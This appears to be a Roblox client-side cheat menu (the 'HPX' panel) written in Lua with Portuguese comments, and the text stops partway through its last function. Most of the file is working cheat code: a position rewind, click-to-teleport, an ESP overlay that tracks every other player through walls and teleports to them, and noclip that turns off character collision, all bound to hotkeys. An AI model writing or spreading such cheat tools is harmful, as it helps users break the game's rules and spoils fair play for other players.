	local function trigger(cmd,down)
	 if not cmd or not cmd.Parent then return end
	 if cmd.Name=="CmdPumpkin" then if down then main.AbrirSecao:Fire("Jogos") end; return end
	 if down and cmd.Parent==main.Jogadores.Comandos and main.Jogadores.Comandos.PlayerSelecionado.Value=="" then main.AbrirSecao:Fire("Jogadores"); return end
	 if cmd:FindFirstChild("Executar") then cmd.Executar:Fire(down) end
	end
	local held,pointer
	local function releasePointer() if held then trigger(held,false) end; held,pointer=nil,nil end
	UIS.InputEnded:Connect(function(a) if held and (a==pointer or a.UserInputType==Enum.UserInputType.MouseButton1) then releasePointer() end end)
	UIS.WindowFocusReleased:Connect(releasePointer)
	local function bind(button,resolve)
	 local function allowed(a)
	  if not a or (a.UserInputType~=Enum.UserInputType.Touch and a.UserInputType~=Enum.UserInputType.MouseButton1) then return true end
	  local box=button:FindFirstChild("Atalho") or button.Tecla
	  if a.Position.X >= box.AbsolutePosition.X then return false end
	  return button.Parent.Name~="Ajustes" or a.Position.Y < button.AbsolutePosition.Y+button.AbsoluteSize.Y*.52
	 end
	 button.InputBegan:Connect(function(a) if a.UserInputType~=Enum.UserInputType.MouseButton1 and a.UserInputType~=Enum.UserInputType.Touch then return end; local cmd=resolve(); if cmd and cmd.Name=="CmdReverso" and not held and allowed(a) then held,pointer=cmd,a; trigger(cmd,true) end end)
	 button.Activated:Connect(function(a) if not allowed(a) then return end local cmd=resolve(); if cmd and cmd.Name~="CmdReverso" then trigger(cmd,true) end end)
	end
	for _,cmd in ipairs(main:GetDescendants()) do
	 local id=cmd:GetAttribute("ComandoId")
	 if id and cmd:FindFirstChild("Favoritar") and cmd:FindFirstChild("Atalho") then
	  commands[id]=cmd; cmd.Favoritar.Activated:Connect(function() favorite(cmd) end)
	  if id~="Pumpkin" then bind(cmd,function() return cmd end) end
	  cmd:GetPropertyChangedSignal("BackgroundColor3"):Connect(draw); cmd.Titulo:GetPropertyChangedSignal("Text"):Connect(draw)
	 end
	end
	local function codeFor(v)
	 local digits={"Zero","One","Two","Three","Four","Five","Six","Seven","Eight","Nine"}
	 if v:match("^[A-Z]$") then return Enum.KeyCode[v] end
	 if v:match("^%d$") then return Enum.KeyCode[digits[tonumber(v)+1]] end
	end
	local keys,owners={},_G.HPX_Atalhos
	local reserved={H=true,F=true,M=true}
	local function setShortcut(cmd,raw)
	 local value=(raw or ""):upper():match("^%s*(.-)%s*$"); local code=codeFor(value)
	 if value~="" and not code then return false,"INVÁLIDA" end
	 if code and (reserved[value] or (keys[code] and keys[code]~=cmd) or (owners[code.Name] and owners[code.Name]~="HPX_"..cmd.Name)) then return false,"USADA" end
	 local old=codeFor(cmd:GetAttribute("Tecla") or "")
	 if old then keys[old]=nil; if owners[old.Name]=="HPX_"..cmd.Name then owners[old.Name]=nil end end
	 cmd:SetAttribute("Tecla",value); cmd.Atalho.Text=value
	 if code then keys[code]=cmd; owners[code.Name]="HPX_"..cmd.Name end
	 draw(); save(); return true
	end
	local function attachEditor(box,resolve)
	 local editing,revision
	 revision=0
	 box.ClearTextOnFocus=false
	 box.Focused:Connect(function()
	  revision+=1
	  editing=resolve()
	  box.Text=editing and editing:GetAttribute("Tecla") or ""
	  box.CursorPosition=#box.Text+1
	  if box.Text~="" then box.SelectionStart=1 end
	 end)
	 box.FocusLost:Connect(function(enter,action)
	  local cmd=resolve()
	  if not cmd or cmd~=editing then draw() return end
	  local old=cmd:GetAttribute("Tecla") or ""
	  local value=box.Text:upper():match("^%s*(.-)%s*$")
	  if (action and action.KeyCode==Enum.KeyCode.Escape) or value==old or (value=="" and not enter) then
	   box.Text=old
	   return
	  end
	  local ok,msg=setShortcut(cmd,value)
	  if ok then box.Text=value return end
	  box.Text=msg
	  local token=revision
	  task.delay(1.3,function()
	   if token==revision and box.Parent and resolve()==cmd then box.Text=old end
	  end)
	 end)
	end
	for id,cmd in commands do
	 attachEditor(cmd.Atalho,function() return cmd end)
	 local loaded=saved.shortcuts and saved.shortcuts[id]
	 if type(loaded)=="string" then setShortcut(cmd,loaded) end
	end
	for i=1,4 do
	 local function resolve() return favorites[i] end
	 bind(panel.Lista["Favorito"..i],resolve)
	 attachEditor(slotKeys[i],resolve)
	end
	local byId={}; for id,cmd in pairs(commands) do byId[id]=cmd end
	for _,id in ipairs(saved.favorites or {}) do local cmd=byId[id]; if cmd and #favorites<4 then table.insert(favorites,cmd); cmd:SetAttribute("Favorito",true) end end
	draw()
	loading=false
	local function scrollify(o)
	 if not o or not o:IsA("ScrollingFrame") then return end
	 o.Active=true; o.ScrollingEnabled=true; o.ScrollingDirection=Enum.ScrollingDirection.Y; o.ScrollBarThickness=5; o.VerticalScrollBarInset=Enum.ScrollBarInset.Always; o.AutomaticCanvasSize=Enum.AutomaticSize.Y; o.CanvasSize=UDim2.fromOffset(0,0); o.ClipsDescendants=true
	end
	scrollify(main.Movimento:FindFirstChild("Acoes")); scrollify(main.Movimento:FindFirstChild("Ajustes")); scrollify(main.Jogadores:FindFirstChild("Comandos"))
	scrollify(main.Jogos.RoVibes)
	local heldKey
	UIS.InputBegan:Connect(function(a,processed)
	 if processed or UIS:GetFocusedTextBox() or a.UserInputType~=Enum.UserInputType.Keyboard then return end
	 local cmd=keys[a.KeyCode]; if not cmd then return end
	 if cmd==commands.Reverso then heldKey=a.KeyCode end; trigger(cmd,true)
	end)
	UIS.InputEnded:Connect(function(a) if heldKey and a.KeyCode==heldKey then trigger(commands.Reverso,false); heldKey=nil end end)
	UIS.WindowFocusReleased:Connect(function() if heldKey then trigger(commands.Reverso,false); heldKey=nil end end)
end
local function JHRDG_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Movimento.Acoes.CmdReverso.AcaoReverso
    local script = Instance.new("LocalScript")
    script.Name = "AcaoReverso"
    script.Parent = Converted["_CmdReverso"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	-- Versão independente, escrita para este painel.
	-- LocalScript dentro do botão; TextButton/TextBox 'Atalho' para o atalho.

	local Players = game:GetService('Players')
	local UIS = game:GetService('UserInputService')
	local RunService = game:GetService('RunService')

	local player = Players.LocalPlayer
	local button = script.Parent

	assert(button:IsA('GuiButton'), 'Coloque este LocalScript dentro do botão.')

	local HISTORY_SECONDS = 30
	local RECORD_FPS = 30
	local REWIND_SPEED = 1

	-- Vazio: usa as animações que já existem no personagem.
	local CUSTOM_WALK_ID = ''

	local STEP = 1 / RECORD_FPS
	local CAPACITY = math.ceil(HISTORY_SECONDS * RECORD_FPS) + 2


	-- cor original + cor enquanto estiver voltando
	local COR_ORIGINAL = button.BackgroundColor3
	local COR_REWIND = Color3.fromRGB(0, 170, 0)

	local rewinding, destroyed = false, false
	local character, humanoid, root, animator

	local history, first, count, clock, nextRecord =
		table.create(CAPACITY), 1, 0, 0, 0

	local cursor, index, current, saved = 0, 0, nil, nil

	local activeTrack, activeId
	local animationCache = {}
	local connections = {}
	local deathConnection

	local generation = 0
	local walkId, jumpId, fallId

	---------------------------------------------------
	-- CONEXÕES
	---------------------------------------------------

	local function connect(signal, callback)
		local connection = signal:Connect(callback)
		table.insert(connections, connection)
		return connection
	end

	---------------------------------------------------
	-- BOTÃO
	---------------------------------------------------

	local function refreshButton()
		button.BackgroundColor3 =
			rewinding and COR_REWIND or COR_ORIGINAL
	end

	---------------------------------------------------
	-- TECLA
	---------------------------------------------------


	---------------------------------------------------
	-- HISTÓRICO
	---------------------------------------------------

	local function physical(i)
		return ((first + i - 2) % CAPACITY) + 1
	end

	local function frame(i)
		return history[physical(i)]
	end

	local function clearHistory()
		table.clear(history)
		first, count, clock, nextRecord = 1, 0, 0, 0
		current = nil
	end

	local function push(value)
		if count < CAPACITY then
			count += 1
			history[physical(count)] = value
		else
			history[first] = value
			first = first % CAPACITY + 1
		end
	end

	---------------------------------------------------
	-- ANIMAÇÕES
	---------------------------------------------------

	local function stopVisual()
		if activeTrack then
			activeTrack:Stop(0.1)
		end

		activeTrack, activeId = nil, nil
	end

	local function clearAnimations()
		stopVisual()

		for _, entry in pairs(animationCache) do
			if entry.track then
				entry.track:Destroy()
			end

			entry.animation:Destroy()
		end

		table.clear(animationCache)
	end

	local function animationFrom(folderName)
		local animate = character and character:FindFirstChild('Animate')
		local folder = animate and animate:FindFirstChild(folderName)
		local animation = folder and folder:FindFirstChildWhichIsA('Animation', true)

		return animation and animation.AnimationId or nil
	end

	local function validId(id)
		return type(id) == 'string'
			and id:match('%d+')
			and not id:match('^rbxassetid://0$')
	end

	local function showAnimation(id, speed)
		if not validId(id) or not animator then
			stopVisual()
			return
		end

		if activeId == id and activeTrack and activeTrack.IsPlaying then
			activeTrack:AdjustSpeed(speed)
			return
		end

		stopVisual()

		local entry = animationCache[id]

		if not entry then
			local animation = Instance.new('Animation')
			animation.AnimationId = id

			local ok, track = pcall(function()
				return animator:LoadAnimation(animation)
			end)

			entry = {
				animation = animation,
				track = ok and track or nil
			}

			animationCache[id] = entry

			if not ok then
				warn('[TEMPO] Não foi possível carregar animação:', id, track)
			end
		end

		if not entry.track then
			return
		end

		activeId, activeTrack = id, entry.track

		activeTrack.Priority = Enum.AnimationPriority.Action4
		activeTrack.Looped = true
		activeTrack:Play(0.1, 1, speed)
	end

	local function recordedLocomotion()
		if not animator then
			return nil, 1
		end

		local best, weight = nil, -1

		for _, track in ipairs(animator:GetPlayingAnimationTracks()) do
			if track.Priority.Value <= Enum.AnimationPriority.Movement.Value
				and track.WeightCurrent > weight
				and track.Animation then

				best, weight = track, track.WeightCurrent
			end
		end

		if best then
			return best.Animation.AnimationId, math.abs(best.Speed)
		end

		return nil, 1
	end

	---------------------------------------------------
	-- GRAVAR
	---------------------------------------------------

	local function record()
		local id, speed = recordedLocomotion()

		push({
			time = clock,
			cf = root.CFrame,
			velocity = root.AssemblyLinearVelocity,
			angular = root.AssemblyAngularVelocity,
			state = humanoid:GetState(),
			grounded = humanoid.FloorMaterial ~= Enum.Material.Air,
			animation = id,
			animationSpeed = speed
		})

		while count > 1
			and clock - frame(2).time > HISTORY_SECONDS do

			history[first] = nil
			first = first % CAPACITY + 1
			count -= 1
		end
	end

	---------------------------------------------------
	-- APLICAR VOLTA
	---------------------------------------------------

	local function apply()
		while index > 1 and frame(index).time > cursor do
			index -= 1
		end

		local a, b =
			frame(index),
			frame(math.min(index + 1, count))

		if not a or not b then
			return
		end

		local duration = b.time - a.time

		local alpha =
			duration > 0
			and math.clamp(
				(cursor - a.time) / duration,
				0,
				1
			)
			or 0

		local selected =
			alpha < 0.5 and a or b

		local cf =
			a.cf:Lerp(b.cf, alpha)

		root.CFrame = cf
		root.AssemblyLinearVelocity = Vector3.zero
		root.AssemblyAngularVelocity = Vector3.zero

		current = current or {}

		current.time, current.cf = cursor, cf

		current.velocity =
			a.velocity:Lerp(b.velocity, alpha)

		current.angular =
			a.angular:Lerp(b.angular, alpha)

		current.state, current.grounded =
			selected.state, selected.grounded

		current.animation, current.animationSpeed =
			selected.animation, selected.animationSpeed

		local distance =
			b.cf.Position - a.cf.Position

		local speed =
			duration > 0
			and Vector3.new(
				distance.X,
				0,
				distance.Z
			).Magnitude / duration
			or 0

		if cursor <= frame(1).time then
			stopVisual()
			return
		end

		if not selected.grounded then

			local id =
				selected.state == Enum.HumanoidStateType.Jumping
				and jumpId
				or fallId

			showAnimation(id, 1)

		elseif speed > 0.5 then

			local id =
				CUSTOM_WALK_ID ~= ''
				and CUSTOM_WALK_ID
				or selected.animation
				or walkId

			local rhythm =
				selected.animation
				and selected.animationSpeed
				or speed / 16

			if CUSTOM_WALK_ID ~= '' then
				rhythm = speed / 16
			end

			showAnimation(
				id,
				math.clamp(
					rhythm * REWIND_SPEED,
					0.25,
					2.5
				)
			)

		else
			stopVisual()
		end
	end

	---------------------------------------------------
	-- PARAR DE VOLTAR
	---------------------------------------------------

	local function stop()
		if not rewinding then
			return
		end

		rewinding = false
		refreshButton()

		stopVisual()

		local keep =
			math.clamp(index, 1, count)

		for i = count, keep + 1, -1 do
			history[physical(i)] = nil
		end

		count, clock, nextRecord =
			keep, cursor, cursor + STEP

		if current then
			if current.time > frame(count).time then
				push(current)
			else
				history[physical(count)] = current
			end
		end

		if root and root.Parent and saved then
			root.Anchored = saved.anchored

			if current and not root.Anchored then
				root.AssemblyLinearVelocity = current.velocity
				root.AssemblyAngularVelocity = current.angular
			end
		end

		if humanoid and humanoid.Parent and saved then
			humanoid.AutoRotate = saved.autoRotate

			if current and humanoid.Health > 0 then
				humanoid:ChangeState(current.state)
			end
		end

		if saved
			and saved.animate
			and saved.animate.Parent then

			saved.animate.Enabled =
				saved.animateEnabled
		end

		saved, current = nil, nil
	end

	---------------------------------------------------
	-- COMEÇAR A VOLTAR
	---------------------------------------------------

	local function start()
		if rewinding
			or not root
			or not root.Parent
			or not humanoid
			or humanoid.Health <= 0 then

			return
		end

		if humanoid.SeatPart then
			warn('[TEMPO] Saia do assento antes de usar.')
			return
		end

		if count < 2 then
			warn('[TEMPO] Ande um pouco para gravar o caminho.')
			return
		end

		animator =
			humanoid:FindFirstChildOfClass('Animator')

		if not animator then
			warn('[TEMPO] Animator não encontrado.')
			return
		end

		walkId =
			animationFrom('walk')
			or animationFrom('run')

		jumpId, fallId =
			animationFrom('jump'),
			animationFrom('fall')

		local animate =
			character:FindFirstChild('Animate')

		if not animate
			or not animate:IsA('LocalScript') then

			animate = nil
		end

		saved = {
			anchored = root.Anchored,
			autoRotate = humanoid.AutoRotate,
			animate = animate,
			animateEnabled = animate and animate.Enabled
		}

		if animate then
			animate.Enabled = false
		end

		for _, track in ipairs(animator:GetPlayingAnimationTracks()) do
			if track.Priority.Value <= Enum.AnimationPriority.Movement.Value then
				track:Stop(0.1)
			end
		end

		cursor, index, current =
			frame(count).time,
			count,
			nil

		rewinding = true

		refreshButton()

		root.Anchored = true
		humanoid.AutoRotate = false

		apply()
	end

	---------------------------------------------------
	-- PERSONAGEM
	---------------------------------------------------

	local function setup(newCharacter)
		generation += 1

		local version = generation

		stop()
		clearAnimations()
		clearHistory()

		if deathConnection then
			deathConnection:Disconnect()
			deathConnection = nil
		end

		character, humanoid, root, animator =
			nil, nil, nil, nil

		local h =
			newCharacter:WaitForChild('Humanoid', 10)

		local r =
			newCharacter:WaitForChild('HumanoidRootPart', 10)

		if destroyed
			or version ~= generation
			or player.Character ~= newCharacter
			or not h
			or not r then

			return
		end

		character, humanoid, root =
			newCharacter, h, r

		animator =
			h:FindFirstChildOfClass('Animator')

		deathConnection =
			h.Died:Connect(function()
				stop()
				clearHistory()
			end)
	end

	connect(player.CharacterAdded, setup)

	connect(player.CharacterRemoving, function(old)
		if old ~= character then
			return
		end

		generation += 1

		stop()
		clearAnimations()
		clearHistory()

		if deathConnection then
			deathConnection:Disconnect()
			deathConnection = nil
		end

		character, humanoid, root, animator =
			nil, nil, nil, nil
	end)

	---------------------------------------------------
	-- SISTEMA DE ATALHO
	---------------------------------------------------

	connect(button.Executar.Event, function(pressed)
	 if pressed then start() else stop() end
	end)
	connect(UIS.WindowFocusReleased, stop)
	connect(UIS.TextBoxFocused, stop)

	---------------------------------------------------
	-- VOLTAR NO TEMPO
	---------------------------------------------------

	connect(RunService.PreSimulation, function(dt)

		if not rewinding then
			return
		end

		if not root
			or not root.Parent
			or humanoid.Health <= 0 then

			stop()
			return
		end

		cursor =
			math.max(
				frame(1).time,
				cursor - dt * REWIND_SPEED
			)

		apply()
	end)

	---------------------------------------------------
	-- GRAVAÇÃO AUTOMÁTICA
	---------------------------------------------------

	connect(RunService.PostSimulation, function(dt)

		-- agora não precisa clicar para ativar a gravação
		if rewinding
			or not root
			or not root.Parent
			or humanoid.Health <= 0 then

			return
		end

		clock += dt

		if clock >= nextRecord then
			nextRecord = clock + STEP
			record()
		end
	end)

	---------------------------------------------------
	-- DESTRUIR
	---------------------------------------------------

	script.Destroying:Connect(function()

		destroyed = true
		generation += 1

		stop()
		clearAnimations()

		if deathConnection then
			deathConnection:Disconnect()
		end

		for _, connection in ipairs(connections) do
			connection:Disconnect()
		end


		table.clear(history)
	end)

	---------------------------------------------------
	-- INICIAR
	---------------------------------------------------

	refreshButton()

	if player.Character then
		task.spawn(setup, player.Character)
	end
end
local function SATMDJU_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Movimento.Acoes.CmdCliqueTP.AcaoCliqueTP
    local script = Instance.new("LocalScript")
    script.Name = "AcaoCliqueTP"
    script.Parent = Converted["_CmdCliqueTP"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end


	local Players = game:GetService("Players")
	local UserInputService = game:GetService("UserInputService")

	local player = Players.LocalPlayer
	local playerGui = player:WaitForChild("PlayerGui")
	local mouse = player:GetMouse()

	---------------------------------------------------
	-- SISTEMA GLOBAL DE ATALHOS
	---------------------------------------------------





	---------------------------------------------------
	-- REFERÊNCIAS
	---------------------------------------------------

	local clickTpButton = script.Parent
	local moviFrame = clickTpButton.Parent

	local mainFrame =
		clickTpButton:FindFirstAncestor("mainFrame")


	---------------------------------------------------
	-- VARIÁVEIS
	---------------------------------------------------

	local clickTpAtivado = false

	---------------------------------------------------
	-- CORES
	---------------------------------------------------

	local corOriginal = clickTpButton.BackgroundColor3
	local corAtiva = Color3.fromRGB(0, 170, 0)

	---------------------------------------------------
	-- ATUALIZAR BOTÃO
	---------------------------------------------------

	local function atualizarBotao()

		if clickTpAtivado then
			clickTpButton.BackgroundColor3 = corAtiva
		else
			clickTpButton.BackgroundColor3 = corOriginal
		end

	end

	---------------------------------------------------
	-- ATUALIZAR TEXTO DA TECLA
	---------------------------------------------------

	local function alternarClickTP()

		clickTpAtivado = not clickTpAtivado

		atualizarBotao()

	end

	---------------------------------------------------
	-- BOTÃO CLICK TP
	---------------------------------------------------

	clickTpButton.Executar.Event:Connect(function()

		alternarClickTP()

	end)
	local function clicouNaInterface()

		local posicao = UserInputService:GetMouseLocation()

		-- CORRIGIDO:
		-- GetGuiObjectsAtPosition pertence ao PlayerGui,
		-- não ao GuiService.

		local objetos = playerGui:GetGuiObjectsAtPosition(
			posicao.X,
			posicao.Y
		)

		for _, objeto in ipairs(objetos) do

			if objeto.Visible then

				---------------------------------------------------
				-- IGNORAR CLIQUES DENTRO DO PAINEL HPX
				---------------------------------------------------

				if mainFrame then

					if objeto == mainFrame
						or objeto:IsDescendantOf(mainFrame) then

						return true

					end

				end

				---------------------------------------------------
				-- IGNORAR CLIQUES NO CLICK TP
				---------------------------------------------------

				if objeto == clickTpButton
					or objeto:IsDescendantOf(clickTpButton) then

					return true

				end

				---------------------------------------------------
				-- IGNORAR OUTROS ELEMENTOS INTERATIVOS
				---------------------------------------------------

				if objeto:IsA("GuiButton")
					or objeto:IsA("TextBox")
					or objeto.Active then

					return true

				end

			end

		end

		return false

	end

	---------------------------------------------------
	-- CLICK TELEPORT ORIGINAL
	---------------------------------------------------

	mouse.Button1Down:Connect(function()

		if not clickTpAtivado then
			return
		end

		---------------------------------------------------
		-- IGNORAR DIGITAÇÃO
		---------------------------------------------------

		if UserInputService:GetFocusedTextBox() then
			return
		end

		---------------------------------------------------
		-- NÃO TELEPORTAR AO CLICAR NA GUI
		---------------------------------------------------

		if clicouNaInterface() then
			return
		end

		---------------------------------------------------
		-- PERSONAGEM
		---------------------------------------------------

		local character = player.Character

		if not character then
			return
		end

		local root =
			character:FindFirstChild("HumanoidRootPart")

		if not root then
			return
		end

		---------------------------------------------------
		-- POSIÇÃO DO MOUSE
		---------------------------------------------------

		local hit = mouse.Hit

		if not hit then
			return
		end

		local pos = hit.Position

		---------------------------------------------------
		-- TELEPORTAR
		---------------------------------------------------

		root.CFrame = CFrame.new(
			pos.X,
			pos.Y + 3,
			pos.Z
		)

	end)

	---------------------------------------------------
	-- LIMPEZA
	---------------------------------------------------

	atualizarBotao()

end
local function PCZZ_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Movimento.Acoes.CmdEspiao.AcaoEspiao
    local script = Instance.new("LocalScript")
    script.Name = "AcaoEspiao"
    script.Parent = Converted["_CmdEspiao"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	-- ESP + Atalho sem tecla repetida
	-- Coloque este LocalScript dentro do EspButton

	local Players = game:GetService("Players")
	local RunService = game:GetService("RunService")
	local UserInputService = game:GetService("UserInputService")

	local player = Players.LocalPlayer
	local camera = workspace.CurrentCamera



	---------------------------------------------------
	-- REFERÊNCIAS
	---------------------------------------------------

	local espButton = script.Parent
	local movi = espButton.Parent

	---------------------------------------------------
	-- VARIÁVEIS
	---------------------------------------------------

	local espAtivo = false

	local gui
	local markers = {}
	local renderConnection

	---------------------------------------------------
	-- CONFIGURAÇÕES
	---------------------------------------------------

	local MARKER_SIZE = 24
	local ALTURA_ACIMA_DA_CABECA = 1.1

	local DISTANCIA_TRANSPARENTE = 8
	local DISTANCIA_MAXIMA = 120

	---------------------------------------------------
	-- COR ORIGINAL DO BOTÃO
	---------------------------------------------------

	local corOriginal = espButton.BackgroundColor3
	local corAtiva = Color3.fromRGB(0, 170, 0)

	---------------------------------------------------
	-- BOTÕES
	---------------------------------------------------

	local function atualizarBotoes()

		-- Não altera mais o texto do botão,
		-- porque você já tem um Label com o nome.

		if espAtivo then
			espButton.BackgroundColor3 = corAtiva
		else
			espButton.BackgroundColor3 = corOriginal
		end

	end

	local function criarMarker(p)

		if p == player then
			return
		end

		if markers[p] then
			return
		end

		if not gui then
			return
		end

		local btn = Instance.new("ImageButton")

		btn.Name = "ESP_" .. p.Name

		btn.Size = UDim2.new(
			0,
			MARKER_SIZE,
			0,
			MARKER_SIZE
		)

		btn.AnchorPoint = Vector2.new(0.5, 0.5)

		btn.BackgroundColor3 = Color3.fromRGB(47, 47, 71)
		btn.BorderSizePixel = 0

		btn.Visible = false

		btn.Parent = gui

		local corner = Instance.new("UICorner")

		corner.CornerRadius = UDim.new(1, 0)
		corner.Parent = btn

		local stroke = Instance.new("UIStroke")

		stroke.Thickness = 2
		stroke.Color = Color3.fromRGB(164, 164, 188)
		stroke.Parent = btn

		btn.Image =
			"https://www.roblox.com/headshot-thumbnail/image?userId="
			.. p.UserId
			.. "&width=420&height=420&format=png"

		markers[p] = btn

		btn.MouseButton1Click:Connect(function()

			local myChar = player.Character
			local target = p.Character

			if myChar
				and target
				and target:FindFirstChild("HumanoidRootPart") then

				myChar:PivotTo(
					target.HumanoidRootPart.CFrame
						+ Vector3.new(2, 0, 0)
				)
			end
		end)
	end

	---------------------------------------------------
	-- PEGAR POSIÇÃO ACIMA DA CABEÇA
	---------------------------------------------------

	local function getPosicaoAcimaDaCabeca(char)

		local head = char:FindFirstChild("Head")

		if head then
			return head.Position
				+ Vector3.new(
					0,
					ALTURA_ACIMA_DA_CABECA,
					0
				)
		end

		local cf, size = char:GetBoundingBox()

		return cf.Position
			+ Vector3.new(
				0,
				size.Y / 2 + 0.7,
				0
			)
	end

	---------------------------------------------------
	-- LIGAR ESP
	---------------------------------------------------

	local function ligarESP()

		if gui then
			return
		end

		gui = Instance.new("ScreenGui")

		gui.Name = "ESP_Gui"
		gui.ResetOnSpawn = false
		gui.IgnoreGuiInset = true

		gui.Parent = player:WaitForChild("PlayerGui")

		for _, p in pairs(Players:GetPlayers()) do
			criarMarker(p)
		end

		renderConnection = RunService.RenderStepped:Connect(function()

			camera = workspace.CurrentCamera

			local myChar = player.Character
			local myRoot =
				myChar
				and myChar:FindFirstChild("HumanoidRootPart")

			for p, btn in pairs(markers) do

				local char = p.Character
				local root =
					char
					and char:FindFirstChild("HumanoidRootPart")

				if char and root and myRoot then

					local worldPos =
						getPosicaoAcimaDaCabeca(char)

					local screenPos, onScreen =
						camera:WorldToViewportPoint(worldPos)

					if onScreen and screenPos.Z > 0 then

						btn.Visible = true

						btn.Position =
							UDim2.fromOffset(
								screenPos.X,
								screenPos.Y
							)

						local dist =
							(
								myRoot.Position
								- root.Position
							).Magnitude

						local transparencia

						if dist <= DISTANCIA_TRANSPARENTE then

							transparencia = 0.92

						else

							transparencia =
								math.clamp(
									1
									- (
										dist
										/ DISTANCIA_MAXIMA
									),
									0.15,
									0.92
								)
						end

						btn.ImageTransparency =
							transparencia

						btn.BackgroundTransparency =
							transparencia

						local stroke =
							btn:FindFirstChildOfClass("UIStroke")

						if stroke then
							stroke.Transparency =
								transparencia
						end

					else

						btn.Visible = false
					end

				else

					btn.Visible = false
				end
			end
		end)
	end

	---------------------------------------------------
	-- DESLIGAR ESP
	---------------------------------------------------

	local function desligarESP()

		if renderConnection then
			renderConnection:Disconnect()
			renderConnection = nil
		end

		for _, btn in pairs(markers) do
			btn:Destroy()
		end

		markers = {}

		if gui then
			gui:Destroy()
			gui = nil
		end
	end

	---------------------------------------------------
	-- TOGGLE ESP
	---------------------------------------------------

	local function toggleESP()

		espAtivo = not espAtivo

		if espAtivo then
			ligarESP()
		else
			desligarESP()
		end

		atualizarBotoes()
	end

	---------------------------------------------------
	-- BOTÃO ESP
	---------------------------------------------------

	espButton.Executar.Event:Connect(function()

		toggleESP()

	end)
	Players.PlayerAdded:Connect(function(p)

		if espAtivo then
			criarMarker(p)
		end
	end)

	---------------------------------------------------
	-- PLAYER SAIU
	---------------------------------------------------

	Players.PlayerRemoving:Connect(function(p)

		if markers[p] then

			markers[p]:Destroy()
			markers[p] = nil

		end
	end)

	---------------------------------------------------
	-- INICIAR
	---------------------------------------------------

	atualizarBotoes()
end
local function CEOJGRJ_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Movimento.Acoes.CmdNoclip.AcaoNoclip
    local script = Instance.new("LocalScript")
    script.Name = "AcaoNoclip"
    script.Parent = Converted["_CmdNoclip"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	local Players = game:GetService("Players")
	local RunService = game:GetService("RunService")
	local UserInputService = game:GetService("UserInputService")

	local player = Players.LocalPlayer
	local playerGui = player:WaitForChild("PlayerGui")

	---------------------------------------------------
	-- REFERENCIAS
	---------------------------------------------------

	local noclipButton = script.Parent
	local moviFrame = noclipButton.Parent


	---------------------------------------------------
	-- SISTEMA GLOBAL DE ATALHOS
	---------------------------------------------------


	---------------------------------------------------
	-- VARIAVEIS
	---------------------------------------------------

	local noclipAtivado = false

	local noclipConnection = nil
	local trackedCharacter = nil

	---------------------------------------------------
	-- CORES
	---------------------------------------------------

	local corOriginal = noclipButton.BackgroundColor3
	local corAtiva = Color3.fromRGB(0, 170, 0)

	---------------------------------------------------
	-- ATUALIZAR BOTAO
	---------------------------------------------------

	local function atualizarBotao()
		if noclipAtivado then
			noclipButton.BackgroundColor3 = corAtiva
		else
			noclipButton.BackgroundColor3 = corOriginal
		end
	end

	---------------------------------------------------
	-- ATUALIZAR TEXTO DA TECLA
	---------------------------------------------------

	local function restaurarColisoes(character)
		local alvo = character or trackedCharacter or player.Character

		if alvo then
			for _, part in ipairs(alvo:GetDescendants()) do
				if part:IsA("BasePart") then
					pcall(function()
						-- Reativa explicitamente a colisao ao desligar.
						part.CanCollide = true
					end)
				end
			end
		end

		trackedCharacter = nil
	end

	local function aplicarNoclip()
		local character = player.Character
		if not character then
			return
		end

		if trackedCharacter ~= character then
			restaurarColisoes(trackedCharacter)
			trackedCharacter = character
		end

		for _, part in ipairs(character:GetDescendants()) do
			if part:IsA("BasePart") then
				part.CanCollide = false
			end
		end
	end

	local function desligarNoclip()
		if noclipConnection then
			noclipConnection:Disconnect()
			noclipConnection = nil
		end

		restaurarColisoes(trackedCharacter)
	end

	local function ligarNoclip()
		aplicarNoclip()

		if noclipConnection then
			noclipConnection:Disconnect()
		end

		local proximaAtualizacao = 0
		noclipConnection = RunService.Heartbeat:Connect(function()
			if not noclipAtivado then
				return
			end

			local agora = os.clock()
			if agora < proximaAtualizacao then
				return
			end

			proximaAtualizacao = agora + 0.05
			aplicarNoclip()
		end)
	end

	local function alternarNoclip()
		noclipAtivado = not noclipAtivado

		if noclipAtivado then
			ligarNoclip()
		else
			desligarNoclip()
		end

		atualizarBotao()
	end

	---------------------------------------------------
	-- DEFINIR TECLA
	---------------------------------------------------

	noclipButton.Executar.Event:Connect(function()
		alternarNoclip()
	end)
	script.Destroying:Connect(function()

		noclipAtivado = false
		desligarNoclip()
	end)

	player.CharacterRemoving:Connect(function(character)
		if character == trackedCharacter then
			restaurarColisoes(character)
		end
	end)

	player.CharacterAdded:Connect(function()
		if noclipAtivado then
			task.defer(aplicarNoclip)
		end
	end)

	---------------------------------------------------
	-- INICIAR
	---------------------------------------------------

	atualizarBotao()

end
local function ISVOM_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Movimento.Acoes.CmdFantasma.AcaoFantasma
    local script = Instance.new("LocalScript")
    script.Name = "AcaoFantasma"
    script.Parent = Converted["_CmdFantasma"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	-- Um unico LocalScript dentro de FantasmaVerButton.
	-- O detector e o popup sao criados apenas ao ativar o botao.
	local function iniciarFantasma(startup)
		local Players = game:GetService("Players")
		local UIS = game:GetService("UserInputService")
		local RunService = game:GetService("RunService")
		local LP = Players.LocalPlayer
		local PlayerGui = LP and LP:FindFirstChildOfClass("PlayerGui")
		if not startup.enabled or not PlayerGui then return nil end

		local CFG = startup.config or {
			CorFantasma = Color3.fromRGB(120, 205, 255),
			Intensidade = 100, Transparencia = 40, Mostrar = true,
			LimiteParte = 0.95, LimiteAtivar = 0.60, LimiteDesativar = 0.35,
		}
		startup.config = CFG
		local TEMA = {
			Fundo = Color3.fromRGB(9, 14, 32),
			Secundario = Color3.fromRGB(25, 31, 49),
